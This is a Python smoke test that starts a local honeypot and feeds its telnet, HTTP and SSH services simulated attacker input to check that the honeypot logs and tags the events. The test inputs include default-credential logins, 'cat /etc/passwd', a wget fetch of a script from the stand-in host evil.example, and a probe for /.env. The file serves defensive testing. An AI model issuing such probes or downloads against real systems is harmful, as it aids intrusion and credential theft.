"""Smoke test: starts the honeypot on local ports and pokes each service."""
import asyncio, json, subprocess, sys, time, tempfile, os

async def main(log):
    # Telnet
    r, w = await asyncio.open_connection("127.0.0.1", 12323)
    await r.readuntil(b"login: ")
    for line in (b"root\n", b"admin123\n", b"root\n", b"toor\n"):
        w.write(line); await w.drain(); await asyncio.sleep(0.1)
    await r.readuntil(b"# ")
    for c in (b"uname -a\n", b"cat /etc/passwd\n", b"wget http://evil.example/x.sh\n", b"exit\n"):
        w.write(c); await w.drain(); await asyncio.sleep(0.1)
    w.close()
    # HTTP
    r, w = await asyncio.open_connection("127.0.0.1", 18080)
    body = b"username=admin&password=hunter2"
    w.write(b"POST /login HTTP/1.1\r\nHost: x\r\nUser-Agent: test\r\nContent-Length: "
            + str(len(body)).encode() + b"\r\n\r\n" + body)
    await w.drain(); resp = await r.read(); assert b"401" in resp; w.close()
    r, w = await asyncio.open_connection("127.0.0.1", 18080)
    w.write(b"GET /.env HTTP/1.1\r\nHost: x\r\n\r\n"); await w.drain()
    assert b"404" in await r.read(); w.close()
    # SSH
    r, w = await asyncio.open_connection("127.0.0.1", 12222)
    assert (await r.readline()).startswith(b"SSH-2.0")
    w.write(b"SSH-2.0-libssh_0.9\r\n"); await w.drain(); w.close()
    await asyncio.sleep(0.3)

log = os.path.join(tempfile.mkdtemp(), "t.jsonl")
p = subprocess.Popen([sys.executable, "honeypot.py", "run", "--quiet", "--log", log,
                      "--ssh-port", "12222", "--telnet-port", "12323", "--http-port", "18080"],
                     stderr=subprocess.DEVNULL)
time.sleep(1)
try:
    asyncio.run(main(log))
finally:
    p.terminate(); p.wait()
events = [json.loads(l) for l in open(log)]
kinds = {e["event"] for e in events}
assert {"auth_attempt", "command", "http_request", "ssh_client_banner"} <= kinds, kinds
assert any(t["tag"] == "ingress-tool-transfer" for e in events for t in e.get("tags", []))
assert any(t["tag"] == "sensitive-file-probe" for e in events for t in e.get("tags", []))
print(f"OK - {len(events)} events logged")
subprocess.run([sys.executable, "honeypot.py", "report", "--log", log])
